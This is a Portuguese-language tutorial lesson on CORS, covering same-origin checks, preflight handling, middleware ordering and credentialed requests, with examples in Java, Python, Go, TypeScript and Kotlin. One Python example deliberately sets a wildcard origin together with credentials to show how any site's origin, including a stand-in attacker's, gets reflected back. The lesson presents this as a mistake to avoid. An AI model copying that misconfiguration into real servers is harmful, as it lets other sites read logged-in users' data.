+++
title = "CORS e CSP"
npc = "Sentinela Bráulio"
hello = [
  "Das seteiras eu vejo quem chega e de que portão vem.",
  "Mensageiro de fora pode deixar a carta. Ler a resposta, só com o meu sinal.",
]
after = "Lista na mão, sinal só para quem consta, e nenhum script sem a marca do dia."

[techniques.explicit-origins]
name = "Lista fixa de origens"
desc = "Allow-Origin só para origens listadas, nunca o Origin refletido nem * com credenciais."

[techniques.cors-before-auth]
name = "CORS antes da autenticação"
desc = "O CORS age antes da autenticação e responde o preflight, que chega sem token (em Spring Security, http.cors() na cadeia)."

[techniques.csp-nonce]
name = "CSP com nonce"
desc = "script-src com nonce novo por resposta: só roda o script marcado, o injetado fica de fora."
+++

# Quem bloqueia é o navegador

- Origem é esquema + host + porta. O JavaScript pode enviar para outra origem, mas só lê a resposta se o servidor liberar.
- O CORS afrouxa a regra do navegador. Curl e Postman não têm CORS, e não protegem o servidor.
- Um 401 ou 500 sem os cabeçalhos de CORS aparece como "erro de CORS": veja o status real primeiro.
- CORS protege a leitura, não a escrita: um POST simples chega e executa.

## ideia.md

```md
# Quem bloqueia é o navegador
- **Origem** = esquema + host + porta. `api.loja.com.br` já é outra origem que `loja.com.br`.
- O JavaScript pode **enviar** para outra origem, mas não **ler** a resposta.
- O **CORS** (Cross-Origin Resource Sharing, Compartilhamento de Recursos entre Origens) é o servidor afrouxando isso com `Access-Control-Allow-Origin`.
- É a portaria: o entregador deixa o pacote, mas só sobe com aviso.
- Curl, Postman e chamada entre servidores não têm CORS.
- Um 401 ou 500 sem esse cabeçalho também vira "erro de CORS".
- CORS protege a leitura, não a escrita: um POST simples (formulário ou texto puro, sem preflight) chega e executa. Isso é papel da proteção contra **CSRF** (Cross-Site Request Forgery, Falsificação de Requisição entre Sites).
```

```notes
6 = "Sem navegador não há Origin, preflight nem bloqueio."
```

```panel
kind = "table"
title = "Página em https://loja.com.br chama…"
header = ["Destino", "Mesma origem?", "Por quê"]
rows = [
  ["`https://loja.com.br/api`", "sim", "esquema, host e porta iguais"],
  ["`https://api.loja.com.br`", "não", "host diferente"],
  ["`http://loja.com.br`", "não", "esquema diferente"],
  ["`https://loja.com.br:8443`", "não", "porta diferente"],
]
```

## Origem.java

```java
import java.net.URI;

public class Origem {
    static String origem(String url) {
        URI u = URI.create(url);
        int p = u.getPort() != -1 ? u.getPort()
            : u.getScheme().equals("https") ? 443 : 80;
        return u.getScheme() + "://" + u.getHost()
            + ":" + p;
    }

    public static void main(String[] args) {
        String pagina = "https://loja.com.br";
        for (String alvo : new String[] {
                "https://loja.com.br/api/pedidos",
                "https://api.loja.com.br/pedidos",
                "http://loja.com.br/pedidos",
                "https://loja.com.br:8443/pedidos"})
            System.out.println(alvo + "\n  mesma origem? "
                + origem(pagina).equals(origem(alvo)));
    }
}
```

```output
https://loja.com.br/api/pedidos
  mesma origem? true
https://api.loja.com.br/pedidos
  mesma origem? false
http://loja.com.br/pedidos
  mesma origem? false
https://loja.com.br:8443/pedidos
  mesma origem? false
```

```notes
6 = "Sem porta na URL, vale a padrão do esquema: 443 no https."
```

```python name=origem.py
from urllib.parse import urlsplit


def origem(url: str) -> str:
    u = urlsplit(url)
    porta = u.port or (443 if u.scheme == "https" else 80)
    return f"{u.scheme}://{u.hostname}:{porta}"


pagina = "https://loja.com.br"
for alvo in ["https://loja.com.br/api/pedidos",
               "https://api.loja.com.br/pedidos",
               "http://loja.com.br/pedidos",
               "https://loja.com.br:8443/pedidos"]:
    mesma = origem(pagina) == origem(alvo)
    print(f"{alvo}\n  mesma origem? {mesma}")
```

```output
https://loja.com.br/api/pedidos
  mesma origem? True
https://api.loja.com.br/pedidos
  mesma origem? False
http://loja.com.br/pedidos
  mesma origem? False
https://loja.com.br:8443/pedidos
  mesma origem? False
```

```notes
6 = "Sem porta na URL, `u.port` é None e vale a padrão do scheme: 443 no https."
```

```go name=origem.go
package main

import (
	"fmt"
	"log"
	"net/url"
)

func origem(endereco string) string {
	u, err := url.Parse(endereco)
	if err != nil {
		log.Fatal(err)
	}
	p := u.Port()
	if p == "" {
		p = "80"
		if u.Scheme == "https" {
			p = "443"
		}
	}
	return u.Scheme + "://" + u.Hostname() + ":" + p
}

func main() {
	pagina := "https://loja.com.br"
	for _, alvo := range []string{
		"https://loja.com.br/api/pedidos",
		"https://api.loja.com.br/pedidos",
		"http://loja.com.br/pedidos",
		"https://loja.com.br:8443/pedidos",
	} {
		fmt.Printf("%s\n  mesma origem? %t\n",
			alvo, origem(pagina) == origem(alvo))
	}
}
```

```output
https://loja.com.br/api/pedidos
  mesma origem? true
https://api.loja.com.br/pedidos
  mesma origem? false
http://loja.com.br/pedidos
  mesma origem? false
https://loja.com.br:8443/pedidos
  mesma origem? false
```

```notes
18 = "Sem porta na URL, vale a padrão do esquema: 443 no https."
```

```typescript name=origem.ts
const pagina = "https://shop.example.com";

for (const alvo of [
  "https://shop.example.com/api/orders",
  "https://api.shop.example.com/orders",
  "http://shop.example.com/orders",
  "https://shop.example.com:8443/orders",
]) {
  const mesma = new URL(alvo).origin === pagina;
  console.log(`${alvo}\n  mesma origem? ${mesma}`);
}
```

```output
https://shop.example.com/api/orders
  mesma origem? true
https://api.shop.example.com/orders
  mesma origem? false
http://shop.example.com/orders
  mesma origem? false
https://shop.example.com:8443/orders
  mesma origem? false
```

```notes
9 = "O `origin` da `URL` já omite a porta padrão do esquema: 443 no https."
```

```kotlin name=origem.kt
import java.net.URI

fun origem(url: String): String {
    val u = URI.create(url)
    val port = when {
        u.port != -1 -> u.port
        u.scheme == "https" -> 443
        else -> 80
    }
    return "${u.scheme}://${u.host}:$port"
}

fun main() {
    val pagina = "https://loja.com.br"
    listOf(
        "https://loja.com.br/api/pedidos",
        "https://api.loja.com.br/pedidos",
        "http://loja.com.br/pedidos",
        "https://loja.com.br:8443/pedidos",
    ).forEach {
        println("$it\n  mesma origem? ${origem(pagina) == origem(it)}")
    }
}
```

```output
https://loja.com.br/api/pedidos
  mesma origem? true
https://api.loja.com.br/pedidos
  mesma origem? false
http://loja.com.br/pedidos
  mesma origem? false
https://loja.com.br:8443/pedidos
  mesma origem? false
```

```notes
6 = "Sem porta na URL, vale a padrão do esquema: 443 no https."
```

## incidente-frete.log

{{quiz:c1-incident-1}}

# O preflight e a cadeia do Spring

- Requisição simples sai direto. PUT, DELETE, application/json ou Authorization mandam antes um OPTIONS sem cookie nem token.
- No Spring quem responde o preflight é o processador de CORS, nunca o controller. Fora da lista: 403.
- Como o preflight não leva token, o CORS roda na cadeia do Security antes da autenticação: http.cors().

## ideia.md

```md
# O navegador pergunta antes
- **Simples** é o que um formulário já fazia: GET, HEAD ou POST de formulário ou texto. Sai direto.
- PUT, DELETE, `application/json` ou `Authorization`: antes vai um `OPTIONS`, o **preflight**.
- É o interfone: o porteiro confirma antes de a carta subir.
- Esse `OPTIONS` vai **sem cookie e sem token**.
- Quem responde é o filtro de CORS, não o controller.
- No Spring Security, `http.cors()` põe o CORS na cadeia antes da autenticação. Sem ele, o preflight sem token toma 401 antes de chegar a qualquer `@CrossOrigin`.
```

```panel
kind = "table"
title = "Preflight lado a lado"
header = ["Navegador pergunta", "Servidor responde (200)"]
rows = [
  ["`OPTIONS /api/pedidos`", "`Access-Control-Allow-Origin: https://loja.com.br`"],
  ["`Origin: https://loja.com.br`", "`Access-Control-Allow-Methods: GET,POST,PUT`"],
  ["`Access-Control-Request-Method: POST`", "`Access-Control-Allow-Headers: content-type`"],
  ["`Access-Control-Request-Headers: content-type`", "`Access-Control-Allow-Credentials: true`"],
  ["sem cookie, sem token", "`Access-Control-Max-Age: 3600` e `Vary: Origin`"],
]
```

## Preflight.java

```java
import org.springframework.web.cors.*;
import org.springframework.mock.web.*;

public class Preflight {
    static void tenta(CorsConfiguration cfg, String org,
            String cab) throws Exception {
        var req = new MockHttpServletRequest(
            "OPTIONS", "/api/pedidos");
        req.addHeader("Origin", org);
        req.addHeader("Access-Control-Request-Method",
            "POST");
        req.addHeader("Access-Control-Request-Headers",
            cab);
        var res = new MockHttpServletResponse();
        boolean pre = CorsUtils.isPreFlightRequest(req);
        new DefaultCorsProcessor()
            .processRequest(cfg, req, res);
        String ao = res.getHeader(
            "Access-Control-Allow-Origin");
        System.out.println(org + " " + cab);
        System.out.println("  preflight=" + pre
            + " status=" + res.getStatus()
            + " Allow-Origin=" + ao);
    }

    public static void main(String[] a)
            throws Exception {
        var cfg = new CorsConfiguration();
        cfg.addAllowedOrigin("https://loja.com.br");
        cfg.addAllowedMethod("GET");
        cfg.addAllowedMethod("POST");
        cfg.addAllowedMethod("PUT");
        cfg.addAllowedHeader("Content-Type");
        cfg.setAllowCredentials(true);
        tenta(cfg, "https://loja.com.br",
            "content-type");
        tenta(cfg, "https://loja.com.br",
            "authorization");
        tenta(cfg, "https://evil.example",
            "content-type");
    }
}
```

```output
https://loja.com.br content-type
  preflight=true status=200 Allow-Origin=https://loja.com.br
https://loja.com.br authorization
  preflight=true status=403 Allow-Origin=null
https://evil.example content-type
  preflight=true status=403 Allow-Origin=null
```

```notes
15 = "É preflight se for OPTIONS + Origin + Access-Control-Request-Method."
17 = "Os 403 são do processador: na vida real o navegador nem manda o pedido de verdade."
33 = "Só content-type está na lista. Cabeçalho pedido fora dela, ou origem fora de allowedOrigins, leva 403."
```

## incidente-header.log

{{quiz:c2-incident-1}}

# O preflight e o CORSMiddleware {track=python}

- Requisição simples vai direto. PUT, DELETE, application/json ou Authorization mandam antes um OPTIONS, sem cookie nem token.
- No FastAPI, o CORSMiddleware responde o preflight antes da rota. Fora da lista: 400.
- Como o preflight vai sem token, o CORS envolve a autenticação: é adicionado depois dela.

## ideia.md

```md
# O navegador pergunta antes
- **Simples** é o que um formulário já fazia: GET, HEAD ou POST de formulário ou texto. Vai direto.
- PUT, DELETE, `application/json` ou `Authorization`: vai antes um `OPTIONS`, o **preflight**.
- É o interfone: o porteiro confirma antes de a carta subir.
- Esse `OPTIONS` vai **sem cookie e sem token**.
- No FastAPI, quem responde é o `CORSMiddleware` do Starlette, antes de qualquer rota ou dependência.
- O `add_middleware` envolve por fora: o último adicionado roda primeiro. Adicione o CORS depois do middleware de autenticação.
- O `max_age` diz por quantos segundos o navegador pode reaproveitar a resposta do preflight. O padrão é 600.
```

```panel
kind = "flow"
title = "A ordem da cadeia"
steps = [
  "chega a requisição",
  "CORSMiddleware: preflight? responde e para",
  "auth: confere o token",
  "rota",
]
```

## preflight.py

```python
from fastapi import FastAPI, Request, Response
from fastapi.middleware.cors import CORSMiddleware
from fastapi.testclient import TestClient

LOJA = "https://loja.com.br"


async def auth(request: Request, call_next) -> Response:
    if "authorization" not in request.headers:
        return Response(status_code=401)
    return await call_next(request)


def montar(auth_por_fora: bool) -> FastAPI:
    app = FastAPI()
    if not auth_por_fora:
        app.middleware("http")(auth)
    app.add_middleware(
        CORSMiddleware,
        allow_origins=[LOJA],
        allow_methods=["GET", "POST", "PUT"],
        allow_headers=["content-type"],
        allow_credentials=True,
    )
    if auth_por_fora:  # entrou por último, roda primeiro
        app.middleware("http")(auth)
    return app


def tentar(app: FastAPI, origem: str, cabecalho: str) -> None:
    r = TestClient(app).options("/api/pedidos", headers={
        "Origin": origem,
        "Access-Control-Request-Method": "POST",
        "Access-Control-Request-Headers": cabecalho,
    })
    liberada = r.headers.get("access-control-allow-origin")
    print(origem, cabecalho)
    print(f"  status={r.status_code} Allow-Origin={liberada}")


app = montar(auth_por_fora=False)
tentar(app, LOJA, "content-type")
tentar(app, LOJA, "authorization")
tentar(app, "https://evil.example", "content-type")
print("-- auth por fora do CORS --")
tentar(montar(auth_por_fora=True), LOJA, "content-type")
```

```output
https://loja.com.br content-type
  status=200 Allow-Origin=https://loja.com.br
https://loja.com.br authorization
  status=400 Allow-Origin=https://loja.com.br
https://evil.example content-type
  status=400 Allow-Origin=None
-- auth por fora do CORS --
https://loja.com.br content-type
  status=401 Allow-Origin=None
```

```notes
18 = "O `CORSMiddleware` responde o preflight sozinho: 200 se passa, 400 se não."
22 = "O Starlette sempre soma Accept, Accept-Language, Content-Language e Content-Type a esta lista."
36 = "O 400 de cabeçalho recusado ainda leva o Allow-Origin; o navegador bloqueia do mesmo jeito, porque o preflight precisa de status 2xx."
25 = "A ordem importa: aqui o auth para o OPTIONS antes de o CORS responder."
```

## incidente-origem.log

{{quiz:c2-incident-4}}

# O preflight e o middleware de CORS {track=go}

- Requisição simples sai direto. PUT, DELETE, application/json ou Authorization mandam antes um OPTIONS sem cookie nem token.
- O net/http não traz CORS: um middleware responde o preflight antes do handler. Fora da lista: 403.
- Como o preflight não leva token, o CORS envolve a autenticação, e não o contrário.

## ideia.md

```md
# O navegador pergunta antes
- **Simples** é o que um formulário já fazia: GET, HEAD ou POST de formulário ou texto. Sai direto.
- PUT, DELETE, `application/json` ou `Authorization`: antes vai um `OPTIONS`, o **preflight**.
- É o interfone: o porteiro confirma antes de a carta subir.
- Esse `OPTIONS` vai **sem cookie e sem token**.
- No Go quem responde é um **middleware**, uma função que recebe um `http.Handler` e devolve outro que o envolve.
- `cors(auth(api))`: o CORS roda primeiro. Ao contrário, o preflight sem token para na autenticação.
- `Access-Control-Max-Age` diz por quantos segundos o navegador pode reaproveitar a resposta do preflight.
```

```panel
kind = "flow"
title = "A ordem da cadeia"
steps = [
  "pedido chega",
  "cors: é preflight? responde e para",
  "auth: confere o token",
  "handler",
]
```

## preflight.go

```go
package main

import (
	"fmt"
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
)

const loja = "https://loja.com.br"

var metodos = []string{"GET", "POST", "PUT"}

func cabecalhosOk(pedidos string) bool {
	for h := range strings.SplitSeq(pedidos, ",") {
		h = strings.TrimSpace(h)
		if h != "" && !strings.EqualFold(h, "content-type") {
			return false
		}
	}
	return true
}

func libera(w http.ResponseWriter, origem string) {
	w.Header().Set("Access-Control-Allow-Origin", origem)
	w.Header().Set("Access-Control-Allow-Credentials", "true")
}

func cors(proximo http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		origem := r.Header.Get("Origin")
		metodo := r.Header.Get("Access-Control-Request-Method")
		w.Header().Add("Vary", "Origin")
		if r.Method == http.MethodOptions && metodo != "" {
			h := r.Header.Get("Access-Control-Request-Headers")
			if origem != loja || !cabecalhosOk(h) ||
				!slices.Contains(metodos, metodo) {
				w.WriteHeader(http.StatusForbidden)
				return
			}
			libera(w, origem)
			w.Header().Set("Access-Control-Allow-Methods",
				strings.Join(metodos, ", "))
			w.Header().Set("Access-Control-Allow-Headers", h)
			w.WriteHeader(http.StatusNoContent)
			return
		}
		if origem == loja {
			libera(w, origem)
		}
		proximo.ServeHTTP(w, r)
	})
}

func auth(proximo http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") == "" {
			w.WriteHeader(http.StatusUnauthorized)
			return
		}
		proximo.ServeHTTP(w, r)
	})
}

func tenta(h http.Handler, origem, cab string) {
	r := httptest.NewRequest("OPTIONS", "/api/pedidos", nil)
	r.Header.Set("Origin", origem)
	r.Header.Set("Access-Control-Request-Method", "POST")
	r.Header.Set("Access-Control-Request-Headers", cab)
	w := httptest.NewRecorder()
	h.ServeHTTP(w, r)
	fmt.Println(origem, cab)
	fmt.Printf("  status=%d Allow-Origin=%q\n", w.Code,
		w.Header().Get("Access-Control-Allow-Origin"))
}

func main() {
	api := http.NotFoundHandler()
	h := cors(auth(api))
	tenta(h, loja, "content-type")
	tenta(h, loja, "authorization")
	tenta(h, "https://evil.example", "content-type")
	fmt.Println("-- auth por fora do cors --")
	tenta(auth(cors(api)), loja, "content-type")
}
```

```output
https://loja.com.br content-type
  status=204 Allow-Origin="https://loja.com.br"
https://loja.com.br authorization
  status=403 Allow-Origin=""
https://evil.example content-type
  status=403 Allow-Origin=""
-- auth por fora do cors --
https://loja.com.br content-type
  status=401 Allow-Origin=""
```

```notes
35 = "É preflight se for OPTIONS com Access-Control-Request-Method."
39 = "Origem, método ou cabeçalho fora da lista: 403, sem nenhum Allow-Origin."
85 = "A ordem importa: o auth barra o OPTIONS antes de o CORS responder."
```

## incidente-rota.log

{{quiz:c2-incident-2}}

# O preflight e o CORS no Fastify {track=js-ts}

- Requisição simples sai direto. PUT, DELETE, application/json ou Authorization mandam antes um OPTIONS sem cookie nem token.
- Aqui um hook `onRequest` do Fastify, escrito à mão, responde o preflight antes do handler. Fora da lista: 403.
- Como o preflight não leva token, o hook de CORS é registrado antes do de autenticação.

## ideia.md

```md
# O navegador pergunta antes
- **Simples** é o que um formulário já fazia: GET, HEAD ou POST de formulário ou texto. Sai direto.
- PUT, DELETE, `application/json` ou `Authorization`: antes vai um `OPTIONS`, o **preflight**.
- É o interfone: o porteiro confirma antes de a carta subir.
- Esse `OPTIONS` vai **sem cookie e sem token**.
- No Fastify quem responde é um **hook** `onRequest`: uma função que roda antes do handler. Ele pode encerrar o pedido ali mesmo.
- Os hooks rodam na ordem do registro. CORS primeiro: se a autenticação vier antes, o preflight sem token para nela.
- `Access-Control-Max-Age` diz por quantos segundos o navegador pode reaproveitar a resposta do preflight.
```

```panel
kind = "flow"
title = "A ordem dos hooks"
steps = [
  "pedido chega",
  "cors: preflight? responde e encerra",
  "auth: confere o token",
  "handler",
]
```

## preflight.ts

```typescript
import Fastify from "fastify";

const loja = "https://shop.example.com";
const metodos = ["GET", "POST", "PUT"];

const pedidosOk = (pedidos = ""): boolean =>
  pedidos.split(",").map((h) => h.trim().toLowerCase())
    .every((h) => h === "" || h === "content-type");

function montar(corsPrimeiro: boolean) {
  const app = Fastify();
  const cors = () => app.addHook("onRequest", async (req, res) => {
    const { origin } = req.headers;
    const metodo = req.headers["access-control-request-method"];
    const pedidos = req.headers["access-control-request-headers"];
    res.header("vary", "Origin");
    const preflight = req.method === "OPTIONS" && metodo;
    if (preflight && (origin !== loja || !pedidosOk(pedidos)
        || !metodos.includes(metodo)))
      return res.code(403).send();
    if (origin !== loja) return;
    res.header("access-control-allow-origin", origin);
    res.header("access-control-allow-credentials", "true");
    if (!preflight) return;
    res.header("access-control-allow-methods", metodos.join(", "));
    res.header("access-control-allow-headers", pedidos);
    return res.code(204).send();
  });
  const auth = () => app.addHook("onRequest", async (req, res) => {
    if (!req.headers.authorization) return res.code(401).send();
  });
  // hooks rodam na ordem em que foram registrados
  for (const hook of corsPrimeiro ? [cors, auth] : [auth, cors])
    hook();
  app.post("/api/orders", async () => "ok");
  return app;
}

async function tentar(app: ReturnType<typeof montar>,
    origin: string, hdr: string): Promise<void> {
  const res = await app.inject({
    method: "OPTIONS",
    url: "/api/orders",
    headers: {
      origin,
      "access-control-request-method": "POST",
      "access-control-request-headers": hdr,
    },
  });
  const permitida = res.headers["access-control-allow-origin"];
  console.log(origin, hdr);
  console.log(`  status=${res.statusCode}`
    + ` Allow-Origin=${JSON.stringify(permitida ?? "")}`);
}

const app = montar(true);
await tentar(app, loja, "content-type");
await tentar(app, loja, "authorization");
await tentar(app, "https://evil.example", "content-type");
console.log("-- auth antes do cors --");
await tentar(montar(false), loja, "content-type");
```

```output
https://shop.example.com content-type
  status=204 Allow-Origin="https://shop.example.com"
https://shop.example.com authorization
  status=403 Allow-Origin=""
https://evil.example content-type
  status=403 Allow-Origin=""
-- auth antes do cors --
https://shop.example.com content-type
  status=401 Allow-Origin=""
```

```notes
17 = "É preflight se for OPTIONS com Access-Control-Request-Method."
20 = "Origem, método ou cabeçalho fora da lista: 403, sem nenhum Allow-Origin."
33 = "A ordem de registro é a ordem de execução."
```

## incidente-preflight.log

{{quiz:c2-incident-3}}

# O preflight e o CORS no Ktor {track=kotlin}

- Requisição simples sai direto. PUT, DELETE, application/json ou Authorization mandam antes um OPTIONS sem cookie nem token.
- Aqui um plugin do Ktor, escrito à mão, responde o preflight antes da rota. Fora da lista: 403.
- Como o preflight não leva token, o plugin de CORS é instalado antes do de autenticação.

## ideia.md

```md
# O navegador pergunta antes
- **Simples** é o que um formulário já fazia: GET, HEAD ou POST de formulário ou texto. Sai direto.
- PUT, DELETE, `application/json` ou `Authorization`: antes vai um `OPTIONS`, o **preflight**.
- É o interfone: o porteiro confirma antes de a carta subir.
- Esse `OPTIONS` vai **sem cookie e sem token**.
- No Ktor quem responde é um **plugin** com `onCall`: código que roda antes da rota.
- Os plugins rodam na ordem da instalação, e responder não encerra a cadeia: cada um confere `call.isHandled`. CORS primeiro: se a autenticação vier antes, o preflight sem token para nela.
- `Access-Control-Max-Age` diz por quantos segundos o navegador pode reaproveitar a resposta do preflight.
```

```panel
kind = "flow"
title = "A ordem dos plugins"
steps = [
  "pedido chega",
  "cors: preflight? responde",
  "auth: ainda sem resposta? confere o token",
  "rota",
]
```

## preflight.kt

```kotlin
import io.ktor.client.request.*
import io.ktor.http.*
import io.ktor.server.application.*
import io.ktor.server.request.httpMethod
import io.ktor.server.response.*
import io.ktor.server.testing.*

val Cors = createApplicationPlugin("Cors") {
    val origens = setOf("https://loja.com.br")
    val metodos = setOf("GET", "POST", "PUT")
    val cabecalhos = setOf("content-type")
    onCall { call ->
        if (call.isHandled) return@onCall
        val veio = call.request.headers
        val de = veio["Origin"] ?: return@onCall
        val metodo = veio["Access-Control-Request-Method"]
        val preflight = metodo != null &&
            call.request.httpMethod == HttpMethod.Options
        val pedidos = veio["Access-Control-Request-Headers"]
            ?.split(",").orEmpty()
        val recusado = de !in origens || preflight &&
            (metodo !in metodos || !cabecalhos.containsAll(pedidos))
        if (recusado) {
            call.respond(HttpStatusCode.Forbidden)
            return@onCall
        }
        val resposta = call.response.headers
        resposta.append("Access-Control-Allow-Origin", de)
        resposta.append("Access-Control-Allow-Credentials", "true")
        resposta.append("Vary", "Origin")
        if (preflight) {
            resposta.append("Access-Control-Allow-Methods",
                metodos.joinToString())
            resposta.append("Access-Control-Allow-Headers",
                cabecalhos.joinToString())
            call.respond(HttpStatusCode.OK)
        }
    }
}

val Auth = createApplicationPlugin("Auth") {
    onCall { call ->
        // responder não encerra o pipeline: confira
        if (call.isHandled) return@onCall
        if (call.request.headers["Authorization"] == null)
            call.respond(HttpStatusCode.Unauthorized)
    }
}

fun tenta(
    de: String, cabecalho: String,
    vararg plugins: ApplicationPlugin<Unit>,
) = testApplication {
    plugins.forEach { install(it) }
    val res = client.options("/api/pedidos") {
        header("Origin", de)
        header("Access-Control-Request-Method", "POST")
        header("Access-Control-Request-Headers", cabecalho)
    }
    val liberada = res.headers["Access-Control-Allow-Origin"]
    println("$de $cabecalho")
    println("  ${plugins[0].key.name} primeiro:" +
        " status=${res.status.value} Allow-Origin=$liberada")
}

fun main() {
    val loja = "https://loja.com.br"
    tenta(loja, "content-type", Cors, Auth)
    tenta(loja, "authorization", Cors, Auth)
    tenta("https://evil.example", "content-type", Cors, Auth)
    tenta(loja, "content-type", Auth, Cors)
}
```

```output
https://loja.com.br content-type
  Cors primeiro: status=200 Allow-Origin=https://loja.com.br
https://loja.com.br authorization
  Cors primeiro: status=403 Allow-Origin=null
https://evil.example content-type
  Cors primeiro: status=403 Allow-Origin=null
https://loja.com.br content-type
  Auth primeiro: status=401 Allow-Origin=null
```

```notes
17 = "É preflight se for OPTIONS com Access-Control-Request-Method."
24 = "Origem, método ou cabeçalho fora da lista: 403, sem nenhum Allow-Origin."
71 = "A ordem dos argumentos é a ordem de instalação."
```

## incidente-deploy.log

{{quiz:c2-incident-5}}

# Credenciais pedem origem explícita

- Com cookie ou Authorization, o navegador exige a origem exata e Allow-Credentials: true. O * é recusado.
- O Spring lança IllegalArgumentException para * com credenciais. Para subdomínios, allowedOriginPatterns.
- Refletir o Origin com credenciais deixa qualquer site ler dados do logado. Responda só uma lista fixa.

## ideia.md

```md
# Com credencial, o crachá tem nome
- Com cookie ou `Authorization`, o `Access-Control-Allow-Origin` traz a origem **exata**, e vem `Allow-Credentials: true`.
- Liberar qualquer site com credencial deixaria qualquer um ler os dados de quem está logado.
- Subdomínios variáveis: `allowedOriginPatterns("https://*.loja.com.br")` devolve a origem exata recebida.
- Se a resposta varia com a origem, vai `Vary: Origin`. O Spring já põe.
- O cookie não depende do CORS: um formulário de outro site sai sem preflight e o leva junto, a menos que o cookie seja `SameSite=Lax` ou `Strict`.
```

```notes
5 = "Sem ele, um CDN (Content Delivery Network, Rede de Distribuição de Conteúdo) pode servir à evil.example a resposta feita para a loja."
```

## armadilha.java

{{quiz:c3-trap-1}}

## Credenciais.java

```java
import org.springframework.web.cors.CorsConfiguration;

public class Credenciais {
    public static void main(String[] args) {
        var errada = new CorsConfiguration();
        errada.addAllowedOrigin("*");
        errada.setAllowCredentials(true);
        try {
            errada.checkOrigin("https://loja.com.br");
        } catch (IllegalArgumentException e) {
            System.out.println("1) " + e.getMessage());
        }

        var certa = new CorsConfiguration();
        certa.addAllowedOriginPattern(
            "https://*.loja.com.br");
        certa.setAllowCredentials(true);
        System.out.println("2) " + certa.checkOrigin(
            "https://admin.loja.com.br"));
        System.out.println("3) " + certa.checkOrigin(
            "https://evil.example"));
    }
}
```

```output
1) When allowCredentials is true, allowedOrigins cannot contain the special value "*" since that cannot be set on the "Access-Control-Allow-Origin" response header. To allow credentials to a set of origins, list them explicitly or consider using "allowedOriginPatterns" instead.
2) https://admin.loja.com.br
3) null
```

```notes
20 = "null quer dizer: sem Allow-Origin, o navegador esconde a resposta."
```

```python name=credenciais.py
from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware
from fastapi.testclient import TestClient


def origem_liberada(origem: str, **regras) -> str | None:
    app = FastAPI()
    app.add_middleware(
        CORSMiddleware, allow_credentials=True, **regras)
    r = TestClient(app).options("/", headers={
        "Origin": origem,
        "Access-Control-Request-Method": "GET",
    })
    return r.headers.get("access-control-allow-origin")


print("1)", origem_liberada("https://evil.example",
                         allow_origins=["*"]))

SUBDOMINIOS = r"https://[a-z0-9-]+\.loja\.com\.br"
print("2)", origem_liberada("https://admin.loja.com.br",
                         allow_origin_regex=SUBDOMINIOS))
print("3)", origem_liberada("https://evil.example",
                         allow_origin_regex=SUBDOMINIOS))
```

```output
1) https://evil.example
2) https://admin.loja.com.br
3) None
```

```notes
17 = "O Starlette não recusa `*` com credenciais: responde com a origem que perguntou, seja qual for, e qualquer site lê."
20 = "A regex tem de casar a origem inteira, e `[a-z0-9-]+` é um nome só, mais estrito que `.*`."
23 = "None: sem o Allow-Origin, o navegador esconde a resposta."
```

```go name=credenciais.go
package main

import (
	"errors"
	"fmt"
	"net/url"
	"strings"
)

type Politica struct {
	origem      string // exata, "*" ou "https://*.dominio"
	credenciais bool
}

// quem responde ao pedido: a origem liberada, ou ""
func (p Politica) liberada(origem string) (string, error) {
	if p.origem == "*" && p.credenciais {
		return "", errors.New(`"*" não vale com credenciais: liste as origens`)
	}
	dominio, curinga := strings.CutPrefix(p.origem, "https://*")
	if curinga {
		u, err := url.Parse(origem)
		if err == nil && u.Scheme == "https" &&
			strings.HasSuffix(u.Host, dominio) {
			return origem, nil
		}
		return "", nil
	}
	if origem == p.origem {
		return origem, nil
	}
	return "", nil
}

func main() {
	errada := Politica{"*", true}
	_, err := errada.liberada("https://loja.com.br")
	fmt.Println("1)", err)

	certa := Politica{"https://*.loja.com.br", true}
	a, _ := certa.liberada("https://admin.loja.com.br")
	fmt.Printf("2) %q\n", a)
	b, _ := certa.liberada("https://evil.example")
	fmt.Printf("3) %q\n", b)
}
```

```output
1) "*" não vale com credenciais: liste as origens
2) "https://admin.loja.com.br"
3) ""
```

```notes
17 = "A biblioteca padrão do Go não traz CORS: recusar \"*\" com credenciais é tarefa sua."
24 = "O sufixo guarda o ponto: sem ele, evilloja.com.br passaria."
44 = "Vazio quer dizer: sem Allow-Origin, o navegador esconde a resposta."
```

```typescript name=credenciais.ts
type Politica = {
  origem: string; // exata, "*" ou "https://*.dominio"
  credenciais: boolean;
};

// responde ao pedido: a origem liberada, ou ""
function liberada(p: Politica, origem: string): string {
  if (p.origem === "*" && p.credenciais)
    throw new Error(
      '"*" não combina com credenciais: liste as origens');
  if (p.origem.startsWith("https://*")) {
    const dominio = p.origem.slice("https://*".length);
    const u = URL.parse(origem);
    return u?.protocol === "https:" && u.host.endsWith(dominio)
      ? origem : "";
  }
  return origem === p.origem ? origem : "";
}

const errada = { origem: "*", credenciais: true };
try {
  liberada(errada, "https://shop.example.com");
} catch (e) {
  console.log("1)", (e as Error).message);
}

const certa = {
  origem: "https://*.shop.example.com", credenciais: true,
};
const a = liberada(certa, "https://admin.shop.example.com");
console.log("2)", JSON.stringify(a));
const b = liberada(certa, "https://evil.example");
console.log("3)", JSON.stringify(b));
```

```output
1) "*" não combina com credenciais: liste as origens
2) "https://admin.shop.example.com"
3) ""
```

```notes
8 = "Este CORS é à mão: recusar \"*\" com credenciais é tarefa sua."
14 = "O sufixo guarda o ponto: sem ele, evilshop.example.com passaria."
17 = "Vazio quer dizer: sem Allow-Origin, o navegador esconde a resposta."
```

```kotlin name=credenciais.kt
// origem: exata, "*" ou "https://*.dominio"
class Politica(val origem: String, val credenciais: Boolean) {
    init {
        require(origem != "*" || !credenciais) {
            "\"*\" não combina com credenciais: liste as origens"
        }
    }

    // a origem a responder, ou null
    fun liberada(pedida: String): String? {
        if (!origem.startsWith("https://*"))
            return pedida.takeIf { it == origem }
        val dominio = origem.removePrefix("https://*")
        return pedida.takeIf {
            it.startsWith("https://") && it.endsWith(dominio)
        }
    }
}

fun main() {
    try {
        Politica("*", true)
    } catch (e: IllegalArgumentException) {
        println("1) ${e.message}")
    }

    val certa = Politica("https://*.loja.com.br", true)
    println("2) " +
        certa.liberada("https://admin.loja.com.br"))
    println("3) " + certa.liberada("https://evil.example"))
}
```

```output
1) "*" não combina com credenciais: liste as origens
2) https://admin.loja.com.br
3) null
```

```notes
